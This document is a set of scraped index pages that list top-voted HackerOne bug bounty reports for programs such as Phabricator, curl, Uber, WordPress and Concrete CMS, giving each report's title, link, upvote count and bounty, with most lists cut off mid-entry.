15. [Improper access control lead  To delete anyone comment](https://hackerone.com/reports/273805) to Paragon Initiative Enterprises - 8 upvotes, $100
16. [Directory D...

---
### Source: tops_by_program

Top reports from Legal Robot program at HackerOne:

1. [Remote Code Execution (upload)](https://hackerone.com/reports/116575) to Legal Robot - 60 upvotes, $0
2. [Subdomain takeover at api.legalrobot.com due to non-used domain in Modulus.io.](https://hackerone.com/reports/148770) to Legal Robot - 33 upvotes, $0
3. [Big XSS vulnerability!](https://hackerone.com/reports/216330) to Legal Robot - 31 upvotes, $0
4. [Privilege Escalation to Admin-level Account](https://hackerone.com/reports/261285) to Legal Robot - 25 upvotes, $0
5. [Bypass 8 chars password complexity with 6 chars only due to insecure password reset functionaliy](https://hackerone.com/reports/173195) to Legal Robot - 21 upvotes, $0
6. [Intercom chat session information persists after logout](https://hackerone.com/reports/249798) to Legal Robot - 20 upvotes, $0
7. [AWS hosting bucket for Legal Robots set as public browse and list contents: s3://legalrobot](https://hackerone.com/reports/166861) to Legal Robot - 20 upvotes, $0
8. [Password complexity requirements not enforced](https://hackerone.com/reports/191643) to Legal Robot - 17 upvotes, $0
9. [Homograph IDNs displayed in Description](https://hackerone.com/reports/260938) to Legal Robot - 17 upvotes, $0
10. [Near-duplicate accounts allowed with ignored email mutations](https://hackerone.com/reports/171337) to Legal Robot - 15 upvotes, $0
11. [Domain takeover (legalrobot.co.za)](https://hackerone.com/reports/230525) to Legal Robot - 15 upvotes, $0
12. [2FA manual entry uses wrong encoding](https://hackerone.com/reports/260390) to Legal Robot - 15 upvotes, $0
13. [Email Length Verification ](https://hackerone.com/reports/263589) to Legal Robot - 14 upvotes, $0
14. [Legal Robot AWS S3 Bucket Directory Listing](https://hackerone.com/reports/194142) to Legal Robot - 14 upvotes, $0
15. [content spoofing](https://hackerone.com/reports/167380) to Legal Robot - 13 upvotes, $0
16. [2FA Error Handling on Google Authenticator](https://hackerone.com/reports/249695) t...

---
### Source: tops_by_program

[Back](../README.md)

Top reports from Phabricator program at HackerOne:

1. [Command injection on Phabricator instance with an evil hg branch name](https://hackerone.com/reports/288704) to Phabricator - 38 upvotes, $1000
2. [Phabricator is vulnerable to padding oracle attacks and chosen-ciphertext attacks.](https://hackerone.com/reports/216746) to Phabricator - 21 upvotes, $750
3. [SSRF in notifications.server configuration](https://hackerone.com/reports/850114) to Phabricator - 20 upvotes, $300
4. [Markdown parsing issue enables insertion of malicious tags](https://hackerone.com/reports/758002) to Phabricator - 18 upvotes, $500
5. [Window.opener protection  Bypass](https://hackerone.com/reports/306414) to Phabricator - 18 upvotes, $300
6. [IDOR bug to See hidden slowvote of any user even when you dont have access right](https://hackerone.com/reports/661978) to Phabricator - 15 upvotes, $300
7. [User with only Viewing Privilege can send message to Room](https://hackerone.com/reports/202499) to Phabricator - 14 upvotes, $300
8. [HTML in Diffusion not escaped in certain circumstances](https://hackerone.com/reports/148865) to Phabricator - 12 upvotes, $600
9. [Window.opener fix bypass](https://hackerone.com/reports/317243) to Phabricator - 12 upvotes, $300
10. [Exposing voting results on the Slowvote application without actually voting](https://hackerone.com/reports/434116) to Phabricator - 11 upvotes, $300
11. [Differential "Show Raw File" feature exposes generated files to unauthorised users](https://hackerone.com/reports/213942) to Phabricator - 10 upvotes, $600
12. [Log in a user to another account](https://hackerone.com/reports/774) to Phabricator - 10 upvotes, $300
13. [Administrator can create user without entering high security mode](https://hackerone.com/reports/351361) to Phabricator - 10 upvotes, $300
14. [Broken Authentication and Session Management](https://hackerone.com/reports/17474) to Phabricator - 7 upvotes, $300
15. [Fetching binaries (for software ...

---
### Source: tops_by_program

Top reports from Pornhub program at HackerOne:

1. [[phpobject in cookie] Remote shell/command execution](https://hackerone.com/reports/141956) to Pornhub - 607 upvotes, $20000
2. [Deserialization of untrusted data at https://www.redtube.com/media/hls?s=data](https://hackerone.com/reports/1312641) to Pornhub - 271 upvotes, $10000
3. [idor allows you to delete photos and album from a gallery](https://hackerone.com/reports/380410) to Pornhub - 266 upvotes, $1500
4. [IDOR allows any user to edit others videos](https://hackerone.com/reports/681473) to Pornhub - 248 upvotes, $1500
5. [Publicly exposed SVN repository, ht.pornhub.com](https://hackerone.com/reports/72243) to Pornhub - 211 upvotes, $10000
6. [Blind SQL injection and making any profile comments from any users to disappear using "like" function (2 in 1 issues)](https://hackerone.com/reports/363815) to Pornhub - 211 upvotes, $0
7. [Blind SQL injection in Hall of Fap](https://hackerone.com/reports/295841) to Pornhub - 179 upvotes, $0
8. [CRITICAL ISSUE : Leak of all accounts mail login md5 pass and more](https://hackerone.com/reports/514488) to Pornhub - 157 upvotes, $0
9. [Multiple endpoints are vulnerable to XML External Entity injection (XXE) ](https://hackerone.com/reports/72272) to Pornhub - 138 upvotes, $2500
10. [View storyboard of private video @ ht.pornhub.com](https://hackerone.com/reports/138703) to Pornhub - 130 upvotes, $750
11. [vulnerabilitie](https://hackerone.com/reports/137723) to Pornhub - 127 upvotes, $0
12. [XSS via JavaScript evaluation of an attacker controlled resource at www.pornhub.com](https://hackerone.com/reports/944518) to Pornhub - 109 upvotes, $250
13. [[RCE] Unserialize to XXE - file disclosure on ams.upload.pornhub.com](https://hackerone.com/reports/142562) to Pornhub - 90 upvotes, $0
14. [xss](https://hackerone.com/reports/306554) to Pornhub - 84 upvotes, $0
15. [Reflect XSS on Mobile Search page ](https://hackerone.com/reports/380246) to Pornhub - 79 upvotes, $250
16. [Unsecur...

---
### Source: tops_by_program

Top reports from curl program at HackerOne:

1. [CVE-2021-22901: TLS session caching disaster](https://hackerone.com/reports/1180380) to curl - 75 upvotes, $0
2. [HTTP/3 Stream Dependency Cycle Exploit](https://hackerone.com/reports/3125832) to curl - 59 upvotes, $0
3. [CVE-2025-5399: WebSocket endless loop](https://hackerone.com/reports/3168039) to curl - 57 upvotes, $0
4. [CVE-2020-8177: curl overwrite local file with -J](https://hackerone.com/reports/887462) to curl - 55 upvotes, $0
5. [CVE-2023-38545: socks5 heap buffer overflow](https://hackerone.com/reports/2187833) to curl - 54 upvotes, $0
6. [Memory Leak in libcurl via Location Header Handling (CWE-770)](https://hackerone.com/reports/3158093) to curl - 54 upvotes, $0
7. [CVE-2025-5025: No QUIC certificate pinning with wolfSSL](https://hackerone.com/reports/3153497) to curl - 54 upvotes, $0
8. [CVE-2024-7264: ASN.1 date parser overread](https://hackerone.com/reports/2629968) to curl - 53 upvotes, $0
9. [Buffer overflow in strcpy](https://hackerone.com/reports/2823554) to curl - 52 upvotes, $0
10. [CVE-2020-8286: Inferior OCSP verification](https://hackerone.com/reports/1048457) to curl - 51 upvotes, $0
11. [CVE-2024-9681: HSTS subdomain overwrites parent cache entry](https://hackerone.com/reports/2764830) to curl - 49 upvotes, $0
12. [Hackers Attack Curl Vulnerability Accessing Sensitive Information](https://hackerone.com/reports/2912277) to curl - 48 upvotes, $0
13. [Integer Underflow in src/var.c](https://hackerone.com/reports/3523349) to curl - 46 upvotes, $0
14. [Buffer Overflow Vulnerability in strcpy() Leading to Remote Code Execution](https://hackerone.com/reports/2871792) to curl - 45 upvotes, $0
15. [`Curl_socketpair()` fallback vulnerable to man-in-the-middle attack](https://hackerone.com/reports/3148937) to curl - 45 upvotes, $0
16. [MQTT Protocol Packet Injection via Unchecked CONNACK Remaining Length](https://hackerone.com/reports/3531216) to curl - 45 upvotes, $0
17. [Security check up](https://...

---
### Source: tops_by_program

Top reports from Ubiquiti Inc. program at HackerOne:

1. [Privilege Escalation From user to SYSTEM via unauthenticated command execution ](https://hackerone.com/reports/544928) to Ubiquiti Inc. - 551 upvotes, $0
2. [Privilege-0 to Root Privilege Escalation on EdgeSwitch](https://hackerone.com/reports/511025) to Ubiquiti Inc. - 82 upvotes, $0
3. [Public Jenkins instance with /script enabled](https://hackerone.com/reports/403402) to Ubiquiti Inc. - 74 upvotes, $0
4. [Remote Code Execution at http://tw.corp.ubnt.com](https://hackerone.com/reports/269066) to Ubiquiti Inc. - 61 upvotes, $0
5. [Subdomain takeover on partners.ubnt.com due to non-used CloudFront DNS entry](https://hackerone.com/reports/145224) to Ubiquiti Inc. - 57 upvotes, $0
6. [Login as root without password on EdgeSwitchX](https://hackerone.com/reports/512958) to Ubiquiti Inc. - 56 upvotes, $0
7. [CORS Misconfiguration leading to Private Information Disclosure](https://hackerone.com/reports/430249) to Ubiquiti Inc. - 56 upvotes, $0
8. [Ability to log in as any user without authentication if █████████ is empty](https://hackerone.com/reports/215053) to Ubiquiti Inc. - 54 upvotes, $0
9. [Authentication bypass on sso.ubnt.com via subdomain takeover of ping.ubnt.com](https://hackerone.com/reports/172137) to Ubiquiti Inc. - 53 upvotes, $0
10. [Unrestricted File System Access via Twig Template Injection on dev-ucrm-billing-demo.ubnt.com](https://hackerone.com/reports/301406) to Ubiquiti Inc. - 47 upvotes, $0
11. [Read-Only user can execute arbitraty shell commands on AirOS](https://hackerone.com/reports/139398) to Ubiquiti Inc. - 44 upvotes, $0
12. [View Only to Root Privilege Escalation on UniFi Protect](https://hackerone.com/reports/825764) to Ubiquiti Inc. - 42 upvotes, $0
13. [Firmware download/install vulnerable to CSRF](https://hackerone.com/reports/323852) to Ubiquiti Inc. - 35 upvotes, $0
14. [sqli](https://hackerone.com/reports/207695) to Ubiquiti Inc. - 33 upvotes, $0
15. [[dev-nightly.ubnt.com] Loca...

---
### Source: tops_by_program

Top reports from Verizon Media program at HackerOne:

1. [Local File Include on marketing-dam.yahoo.com](https://hackerone.com/reports/7779) to Verizon Media - 16 upvotes, $2500
2. [Header injection on rmaitrack.ads.vip.bf1.yahoo.com](https://hackerone.com/reports/6322) to Verizon Media - 15 upvotes, $1000
3. [Cross-site scripting on the main page of flickr by tagging a user.](https://hackerone.com/reports/916) to Verizon Media - 12 upvotes, $2173
4. [Store XSS Flicker main page](https://hackerone.com/reports/940) to Verizon Media - 12 upvotes, $1960
5. [XSS Yahoo Messenger Via Calendar.Yahoo.Com ](https://hackerone.com/reports/914) to Verizon Media - 12 upvotes, $677
6. [REMOTE CODE EXECUTION/LOCAL FILE INCLUSION/XSPA/SSRF, view-source:http://sb*.geo.sp1.yahoo.com/, 4/6/14, #SpringClean](https://hackerone.com/reports/6674) to Verizon Media - 10 upvotes, $3000
7. [Loadbalancer + URI XSS #3](https://hackerone.com/reports/9703) to Verizon Media - 9 upvotes, $0
8. [readble .htaccess + Source Code Disclosure  (+ .SVN repository)](https://hackerone.com/reports/7813) to Verizon Media - 8 upvotes, $250
9. [HK.Yahoo.Net Remote Command Execution](https://hackerone.com/reports/2127) to Verizon Media - 7 upvotes, $1276
10. [From Unrestricted File Upload to Remote Command Execution](https://hackerone.com/reports/4836) to Verizon Media - 6 upvotes, $800
11. [SQLi on http://sports.yahoo.com/nfl/draft](https://hackerone.com/reports/1538) to Verizon Media - 5 upvotes, $3705
12. [HTML Injection on flickr screename using IOS App](https://hackerone.com/reports/1483) to Verizon Media - 5 upvotes, $800
13. [Bypass of the Clickjacking protection on Flickr using data URL in iframes](https://hackerone.com/reports/7264) to Verizon Media - 5 upvotes, $250
14. [Information Disclosure ](https://hackerone.com/reports/1091) to Verizon Media - 5 upvotes, $0
15. [Local file inclusion ](https://hackerone.com/reports/1675) to Verizon Media - 4 upvotes, $1390
16. [Significant Information Disclosure/L...

---
### Source: tops_by_program

Top reports from WordPress program at HackerOne:

1. [Stored XSS Vulnerability](https://hackerone.com/reports/643908) to WordPress - 393 upvotes, $500
2. [Stored XSS in Private Message component (BuddyPress)](https://hackerone.com/reports/487081) to WordPress - 331 upvotes, $500
3. [RCE as Admin defeats WordPress hardening and file permissions](https://hackerone.com/reports/436928) to WordPress - 158 upvotes, $800
4. [Stored XSS on byddypress Plug-in via groups name](https://hackerone.com/reports/592316) to WordPress - 131 upvotes, $450
5. [Wordpress unzip_file path traversal](https://hackerone.com/reports/205481) to WordPress - 113 upvotes, $800
6. [Reflected XSS on https://make.wordpress.org via 'channel' parameter](https://hackerone.com/reports/659419) to WordPress - 95 upvotes, $387
7. [CSRF to HTML Injection in Comments](https://hackerone.com/reports/428019) to WordPress - 94 upvotes, $950
8. [Clickjacking on donation page](https://hackerone.com/reports/921709) to WordPress - 88 upvotes, $50
9. [Privilege Escalation via REST API to Administrator leads to RCE](https://hackerone.com/reports/1107282) to WordPress - 86 upvotes, $1125
10. [Potential unprivileged Stored XSS through wp_targeted_link_rel](https://hackerone.com/reports/509930) to WordPress - 80 upvotes, $650
11. [Mssing Authorization on Private Message replies (BuddyPress)](https://hackerone.com/reports/490782) to WordPress - 63 upvotes, $375
12. [plugins.trac.wordpress.org likely vulnerable to Cross Site Tracing (xst), TRACE HTTP method should be disabled](https://hackerone.com/reports/222692) to WordPress - 55 upvotes, $150
13. [Authenticated XXE](https://hackerone.com/reports/1095645) to WordPress - 39 upvotes, $600
14. [Multiple stored XSS in WordPress](https://hackerone.com/reports/221507) to WordPress - 35 upvotes, $1200
15. ["Bad Protocols Validation" Bypass in "wp_kses_bad_protocol_once" using HTML-encoding without trailing semicolons](https://hackerone.com/reports/339483) to WordPress - 34 upvo...

---
### Source: tops_by_program

Top reports from Uber program at HackerOne:

1. [Sensitive user information disclosure at bonjour.uber.com/marketplace/_rpc via the 'userUuid' parameter](https://hackerone.com/reports/542340) to Uber - 641 upvotes, $0
2. [[Pre-Submission][H1-4420-2019] API access to Phabricator on code.uberinternal.com from leaked certificate in git repo](https://hackerone.com/reports/591813) to Uber - 429 upvotes, $39999
3. [Chained Bugs to Leak Victim's Uber's FB Oauth Token](https://hackerone.com/reports/202781) to Uber - 423 upvotes, $0
4. [Reflected XSS and sensitive data exposure, including payment details, on lioncityrentals.com.sg](https://hackerone.com/reports/340431) to Uber - 376 upvotes, $4000
5. [RCE via npm misconfig -- installing internal libraries from the public registry](https://hackerone.com/reports/1007014) to Uber - 325 upvotes, $9000
6. [Change any Uber user's password through /rt/users/passwordless-signup - Account Takeover (critical)](https://hackerone.com/reports/143717) to Uber - 308 upvotes, $0
7. [XSS At "pages.et.uber.com"](https://hackerone.com/reports/156098) to Uber - 259 upvotes, $0
8. [Stored XSS in developer.uber.com](https://hackerone.com/reports/131450) to Uber - 223 upvotes, $7500
9. [Unauthorized access to █████████.com allows access to Uber Brazil tax documents and system.](https://hackerone.com/reports/530441) to Uber - 207 upvotes, $4500
10. [Authentication bypass on auth.uber.com via subdomain takeover of saostatic.uber.com](https://hackerone.com/reports/219205) to Uber - 181 upvotes, $0
11. [Reading Emails in Uber Subdomains](https://hackerone.com/reports/156536) to Uber - 141 upvotes, $0
12. [Open Redirect on central.uber.com allows for account takeover](https://hackerone.com/reports/206591) to Uber - 141 upvotes, $0
13. [uber.com may RCE by Flask Jinja2 Template Injection](https://hackerone.com/reports/125980) to Uber - 132 upvotes, $10000
14. [[First 30] Stored XSS on login.uber.com/oauth/v2/authorize via redirect_uri parameter](https:/...

---
### Source: tops_by_program

Top reports from Sifchain program at HackerOne:

1. [Subdomain Takeover At the Main Domain Of Your Site ](https://hackerone.com/reports/1183296) to Sifchain - 32 upvotes, $200
2. [xmlrpc.php And /wp-json/wp/v2/users FILE IS enable it will used for bruteforce attack and denial of service](https://hackerone.com/reports/1147449) to Sifchain - 17 upvotes, $50
3. [Clickjacking Vulnerability in sifchain.finance](https://hackerone.com/reports/1185949) to Sifchain - 11 upvotes, $0
4. [Information Disclosure on https://rpc.sifchain.finance/](https://hackerone.com/reports/1197035) to Sifchain - 10 upvotes, $0
5. [Wrong implementation of Telegram link on the main page for PC users](https://hackerone.com/reports/1194293) to Sifchain - 7 upvotes, $100
6. [Subdomain Takeover on proxies.sifchain.finance pointing to vercel](https://hackerone.com/reports/1487793) to Sifchain - 6 upvotes, $100
7. [Vulnerable for clickjacking attack](https://hackerone.com/reports/1188639) to Sifchain - 6 upvotes, $0
8. [Email Spoofing on sifchain.finance](https://hackerone.com/reports/1191209) to Sifchain - 6 upvotes, $0
9. [Path Transversal inside saveContracts.js](https://hackerone.com/reports/1196917) to Sifchain - 6 upvotes, $0
10. [Clickjacking misconfiguration bug](https://hackerone.com/reports/1176104) to Sifchain - 6 upvotes, $0
11. [wrong url in hackerone \> goes to wix.com \> unconnected](https://hackerone.com/reports/1187018) to Sifchain - 5 upvotes, $200
12. [Wrong Url in Main Page](https://hackerone.com/reports/1188629) to Sifchain - 4 upvotes, $200
13. [Private RSA key for Vagrant exposed in GitHub repository](https://hackerone.com/reports/1183502) to Sifchain - 4 upvotes, $0
14. [A password in plain text in conf file](https://hackerone.com/reports/1188188) to Sifchain - 4 upvotes, $0
15. [Cross Origin Resource Sharing Misconfiguration | Lead to sensitive information.](https://hackerone.com/reports/1189363) to Sifchain - 4 upvotes, $0
16. [Flaws In Social media Icon on error page which c...

---
### Source: tops_by_program

[Back](../README.md)

Top reports from Vimeo program at HackerOne:

1. [SSRF  leaking internal google cloud data through upload function [SSH Keys, etc..]](https://hackerone.com/reports/549882) to Vimeo - 229 upvotes, $5000
2. [Domain pointing to vimeo portfolio are prone to takeover using on-demand.](https://hackerone.com/reports/387307) to Vimeo - 69 upvotes, $1500
3. [Improper Authentication in Vimeo's API 'versions' endpoint.](https://hackerone.com/reports/328724) to Vimeo - 52 upvotes, $2000
4. [Reflected File Download (RFD) in download video](https://hackerone.com/reports/378941) to Vimeo - 52 upvotes, $700
5. [Watch any Password Video without password](https://hackerone.com/reports/155618) to Vimeo - 43 upvotes, $500
6. [Downloading password protected / restricted videos](https://hackerone.com/reports/145467) to Vimeo - 40 upvotes, $600
7. [All Vimeo Private videos disclosure via Authorization Bypass](https://hackerone.com/reports/137502) to Vimeo - 29 upvotes, $600
8. [OAuth 2 Authorization Bypass via CSRF and Cross Site Flashing](https://hackerone.com/reports/136582) to Vimeo - 28 upvotes, $1000
9. [Make API calls on behalf of another user (CSRF protection bypass)](https://hackerone.com/reports/44146) to Vimeo - 23 upvotes, $1000
10. [Disclosure of sensitive information through Google Cloud Storage bucket](https://hackerone.com/reports/176013) to Vimeo - 22 upvotes, $500
11. [XSS on vimeo.com/home after other user follows you](https://hackerone.com/reports/87854) to Vimeo - 16 upvotes, $1500
12. [Images and Subtitles Leakage from private videos](https://hackerone.com/reports/136850) to Vimeo - 16 upvotes, $125
13. [CSRF on Vimeo via cross site flashing leading to info disclosure and private videos go public](https://hackerone.com/reports/136481) to Vimeo - 14 upvotes, $750
14. [URGENT - Subdomain Takeover on status.vimeo.com due to unclaimed domain pointing to statuspage.io](https://hackerone.com/reports/49663) to Vimeo - 13 upvotes, $100
15. [Vimeo.com Ins...

---
### Source: tops_by_program

Top reports from VK.com program at HackerOne:

1. [CVE-2018-0296](https://hackerone.com/reports/377542) to VK.com - 80 upvotes, $0
2. [Reflected XSS в /video](https://hackerone.com/reports/1052856) to VK.com - 79 upvotes, $500
3. [local file disclosure via FFmpeg hls processing](https://hackerone.com/reports/226756) to VK.com - 77 upvotes, $1000
4. [Stored XSS в личных сообщениях](https://hackerone.com/reports/181823) to VK.com - 67 upvotes, $0
5. [Определение id по номеру телефона](https://hackerone.com/reports/331040) to VK.com - 60 upvotes, $5000
6. [Path Traversal в iOS приложении](https://hackerone.com/reports/1050231) to VK.com - 55 upvotes, $700
7. [Уязвимость в приложении для Android](https://hackerone.com/reports/1343528) to VK.com - 51 upvotes, $3000
8. [Stealing Private Information in VK Android App through PlayerProxy Port Remotely](https://hackerone.com/reports/292761) to VK.com - 50 upvotes, $700
9. [XSS в сюжетах.](https://hackerone.com/reports/1115763) to VK.com - 49 upvotes, $500
10. [XSS Reflected in m.vk.com](https://hackerone.com/reports/1011463) to VK.com - 48 upvotes, $0
11. [Вставляем свой код в мобильном приложении в разделе помощи сообществам](https://hackerone.com/reports/433904) to VK.com - 44 upvotes, $300
12. [Clickjacking vkpay](https://hackerone.com/reports/374817) to VK.com - 44 upvotes, $0
13. [Выполнение API-методов при открытии сообщества/приложения](https://hackerone.com/reports/1354452) to VK.com - 43 upvotes, $2000
14. [[VK Android] Access to app protected components leads to arbitrary code execution](https://hackerone.com/reports/1095633) to VK.com - 43 upvotes, $0
15. [Bypass User Interaction to initiate a VoIP call to Another User](https://hackerone.com/reports/386144) to VK.com - 41 upvotes, $500
16. [Мини-уязвимость в обработке ссылок](https://hackerone.com/reports/726063) to VK.com - 41 upvotes, $0
17. [XSS в upload.php](https://hackerone.com/reports/142135) to VK.com - 38 upvotes, $1500
18. [Reflected Xss On https://vk.co...

---
### Source: tops_by_program

Top reports from MTN Group program at HackerOne:

1. [ SQL Injection on cookie parameter](https://hackerone.com/reports/761304) to MTN Group - 320 upvotes, $0
2. [SQLi | in URL paths](https://hackerone.com/reports/2958619) to MTN Group - 147 upvotes, $0
3. [Yet Another OTP code Leaked in the API Response](https://hackerone.com/reports/2635315) to MTN Group - 130 upvotes, $0
4. [IDOR at mtnmobad.mtnbusiness.com.ng leads to PII leakage. ](https://hackerone.com/reports/1773609) to MTN Group - 127 upvotes, $0
5. [FULL ACCOUNT TAKEOVER](https://hackerone.com/reports/2542372) to MTN Group - 122 upvotes, $0
6. [SQL injection in URL path leads to Database Access](https://hackerone.com/reports/2633959) to MTN Group - 110 upvotes, $0
7. [Authentication Bypass Leads To  Complete Account TakeveOver on ██████████](https://hackerone.com/reports/1709881) to MTN Group - 101 upvotes, $0
8. [Reflected cross site scripting (XSS) attacks Reflected XSS attacks, ](https://hackerone.com/reports/1799197) to MTN Group - 100 upvotes, $0
9. [DOM Based Reflected Cross Site Scripting](https://hackerone.com/reports/2321874) to MTN Group - 100 upvotes, $0
10. [IDOR Leads To  User Profile Modification https://mtnmobad.mtnbusiness.com.ng/app/updateUser](https://hackerone.com/reports/1714638) to MTN Group - 95 upvotes, $0
11. [Ability to Add and Verify Uncontrolled Mobile Numbers Leading to Account Takeover (ATO)](https://hackerone.com/reports/2762462) to MTN Group - 88 upvotes, $0
12. [Remote code execution [CVE-2023-36845]](https://hackerone.com/reports/2182202) to MTN Group - 87 upvotes, $0
13. [Improper Access Controls(Admin Path)](https://hackerone.com/reports/2342461) to MTN Group - 85 upvotes, $0
14. [cross site scripting reflected ](https://hackerone.com/reports/1496897) to MTN Group - 80 upvotes, $0
15. [Unauthorized access to PII leads to Administrator account Takeover](https://hackerone.com/reports/2450685) to MTN Group - 80 upvotes, $0
16. [Admin Dashboard Access Leads to Updating Mercha...

---
### Source: tops_by_program

Top reports from Concrete CMS program at HackerOne:

1. [Remote Code Execution (Reverse Shell) - File Manager](https://hackerone.com/reports/768322) to Concrete CMS - 111 upvotes, $0
2. [Time-base SQL Injection in Search Users](https://hackerone.com/reports/876800) to Concrete CMS - 58 upvotes, $0
3. [Password Reset link hijacking via Host Header Poisoning ](https://hackerone.com/reports/226659) to Concrete CMS - 57 upvotes, $0
4. [SVG file that HTML Included is able to upload via File Manager](https://hackerone.com/reports/437863) to Concrete CMS - 26 upvotes, $0
5. [Arbitrary File delete via PHAR deserialization](https://hackerone.com/reports/921288) to Concrete CMS - 26 upvotes, $0
6. [XSS in select attribute options](https://hackerone.com/reports/753567) to Concrete CMS - 20 upvotes, $0
7. [SSRF thru File Replace](https://hackerone.com/reports/243865) to Concrete CMS - 17 upvotes, $0
8. [Reflected XSS vulnerability in Database name field on installation screen](https://hackerone.com/reports/289330) to Concrete CMS - 17 upvotes, $0
9. ['cnvID' parameter vulnerable to Insecure Direct Object References](https://hackerone.com/reports/265284) to Concrete CMS - 17 upvotes, $0
10. [Authenticated path traversal to RCE](https://hackerone.com/reports/1102067) to Concrete CMS - 16 upvotes, $0
11. [Remote Code Execution through Extension Bypass on Log Functionality](https://hackerone.com/reports/841947) to Concrete CMS - 15 upvotes, $0
12. [Cross Site Scripting (XSS) Stored - Private messaging](https://hackerone.com/reports/768313) to Concrete CMS - 15 upvotes, $0
13. [Local File Inclusion path bypass](https://hackerone.com/reports/147570) to Concrete CMS - 13 upvotes, $0
14. [Stored XSS in Headline TextControl element in Express forms [ concrete5 8.1.0 ]](https://hackerone.com/reports/230278) to Concrete CMS - 12 upvotes, $0
15. [Unauthenticated reflected XSS in preview_as_user function](https://hackerone.com/reports/643442) to Concrete CMS - 12 upvotes, $0
16. [SSRF bypas...

---
### Source: tops_by_program

Top reports from Eternal program at HackerOne:

1. [Stealing Zomato X-Access-Token: in Bulk using HTTP Request Smuggling on api.zomato.com](https://hackerone.com/reports/771666) to Eternal - 557 upvotes, $0
2. [[www.zomato.com] SQLi - /php/██████████ - item_id](https://hackerone.com/reports/403616) to Eternal - 321 upvotes, $4500
3. [Improper Validation at Partners Login](https://hackerone.com/reports/990048) to Eternal - 250 upvotes, $2000
4. [[www.zomato.com] CORS Misconfiguration, could lead to disclosure of sensitive information](https://hackerone.com/reports/426165) to Eternal - 242 upvotes, $550
5. [[www.zomato.com] Availing Zomato Gold membership for free by tampering plan id(s) ](https://hackerone.com/reports/511044) to Eternal - 229 upvotes, $0
6. [SQL Injection in www.hyperpure.com](https://hackerone.com/reports/1044716) to Eternal - 228 upvotes, $2000
7. [[www.zomato.com] Blind XSS on one of the Admin Dashboard](https://hackerone.com/reports/724889) to Eternal - 220 upvotes, $750
8. [Information Disclosure through Sentry Instance ███████](https://hackerone.com/reports/697512) to Eternal - 176 upvotes, $750
9. [Solr Injection in `user_id` parameter at :/v2/leaderboard_v2.json](https://hackerone.com/reports/952501) to Eternal - 137 upvotes, $2000
10. [[api.zomato.com] Able to manipulate order amount](https://hackerone.com/reports/512968) to Eternal - 134 upvotes, $0
11. [Able to manipulate order amount by removing cancellation amount and cause financial impact](https://hackerone.com/reports/614523) to Eternal - 129 upvotes, $0
12. [Add upto 10K rupees to a wallet by paying an arbitrary amount](https://hackerone.com/reports/1408782) to Eternal - 128 upvotes, $2000
13. [Availing Zomato gold by using a random third-party `wallet_id`](https://hackerone.com/reports/938021) to Eternal - 115 upvotes, $2000
14. [[Zomato Order] Insecure deeplink leads to sensitive information disclosure](https://hackerone.com/reports/532225) to Eternal - 112 upvotes, $750
15. [[www....

---
### Source: tops_by_program

Top reports from Open-Xchange program at HackerOne:

1. [Arbitrary local system file read on open-xchange server ](https://hackerone.com/reports/303744) to Open-Xchange - 125 upvotes, $2000
2. [Null pointer dereference in SMTP server function smtp_string_parse](https://hackerone.com/reports/827729) to Open-Xchange - 105 upvotes, $1500
3. [Blind XXE via Powerpoint files](https://hackerone.com/reports/334488) to Open-Xchange - 86 upvotes, $2000
4. [Path Traversal in dict-fs and no-check Escape Character in oauth2-jwt](https://hackerone.com/reports/1132160) to Open-Xchange - 57 upvotes, $982
5. [CSRF combined with IDOR within Document Converter exposes files](https://hackerone.com/reports/398316) to Open-Xchange - 52 upvotes, $500
6. [SSRF - Unchecked Snippet IDs for distributed files](https://hackerone.com/reports/997926) to Open-Xchange - 49 upvotes, $1500
7. [SSRF in VCARD photo upload functionality](https://hackerone.com/reports/296045) to Open-Xchange - 49 upvotes, $850
8. [OX (Guard): Stored Cross-Site Scripting via Incoming Email](https://hackerone.com/reports/156258) to Open-Xchange - 48 upvotes, $1000
9. [Memory corruption in imap-parser.c](https://hackerone.com/reports/537550) to Open-Xchange - 46 upvotes, $5000
10. [SSRF - Blacklist bypass for mail account addition](https://hackerone.com/reports/303378) to Open-Xchange - 43 upvotes, $500
11. [SSRF - Image Sources in HTML Snippets - 727234 bypass](https://hackerone.com/reports/737163) to Open-Xchange - 41 upvotes, $400
12. [[XSS] Style/Event Filter Bypass v3.0](https://hackerone.com/reports/314204) to Open-Xchange - 39 upvotes, $500
13. [SSRF - Office Documents - Image URL](https://hackerone.com/reports/738015) to Open-Xchange - 37 upvotes, $450
14. [SSRF - URL Attachments - 725307 bypass](https://hackerone.com/reports/737161) to Open-Xchange - 37 upvotes, $400
15. [Another window.opener issue](https://hackerone.com/reports/537840) to Open-Xchange - 33 upvotes, $900
16. [SSRF - RSS feed, blacklist bypass (301...

---
### Source: tops_by_program

Top reports from concrete5 program at HackerOne:

1. [Remote Code Execution (Reverse Shell) - File Manager](https://hackerone.com/reports/768322) to concrete5 - 111 upvotes, $0
2. [Time-base SQL Injection in Search Users](https://hackerone.com/reports/876800) to concrete5 - 54 upvotes, $0
3. [Password Reset link hijacking via Host Header Poisoning ](https://hackerone.com/reports/226659) to concrete5 - 51 upvotes, $0
4. [SVG file that HTML Included is able to upload via File Manager](https://hackerone.com/reports/437863) to concrete5 - 25 upvotes, $0
5. [XSS in select attribute options](https://hackerone.com/reports/753567) to concrete5 - 20 upvotes, $0
6. [SSRF thru File Replace](https://hackerone.com/reports/243865) to concrete5 - 17 upvotes, $0
7. [Reflected XSS vulnerability in Database name field on installation screen](https://hackerone.com/reports/289330) to concrete5 - 17 upvotes, $0
8. ['cnvID' parameter vulnerable to Insecure Direct Object References](https://hackerone.com/reports/265284) to concrete5 - 15 upvotes, $0
9. [Cross Site Scripting (XSS) Stored - Private messaging](https://hackerone.com/reports/768313) to concrete5 - 15 upvotes, $0
10. [Remote Code Execution through Extension Bypass on Log Functionality](https://hackerone.com/reports/841947) to concrete5 - 14 upvotes, $0
11. [Local File Inclusion path bypass](https://hackerone.com/reports/147570) to concrete5 - 13 upvotes, $0
12. [Stored XSS in Headline TextControl element in Express forms [ concrete5 8.1.0 ]](https://hackerone.com/reports/230278) to concrete5 - 12 upvotes, $0
13. [Unauthenticated reflected XSS in preview_as_user function](https://hackerone.com/reports/643442) to concrete5 - 12 upvotes, $0
14. [Bypass auth.email-domains](https://hackerone.com/reports/4795) to concrete5 - 9 upvotes, $0
15. [Local File Inclusion Vulnerability in Concrete5 version 5.7.3.1](https://hackerone.com/reports/59665) to concrete5 - 9 upvotes, $0
16. [CSRF Full Account Takeover](https://hackerone.com/reports...

---
### Source: tops_by_program

[Back](../README.md)

Top reports from OLX program at HackerOne:

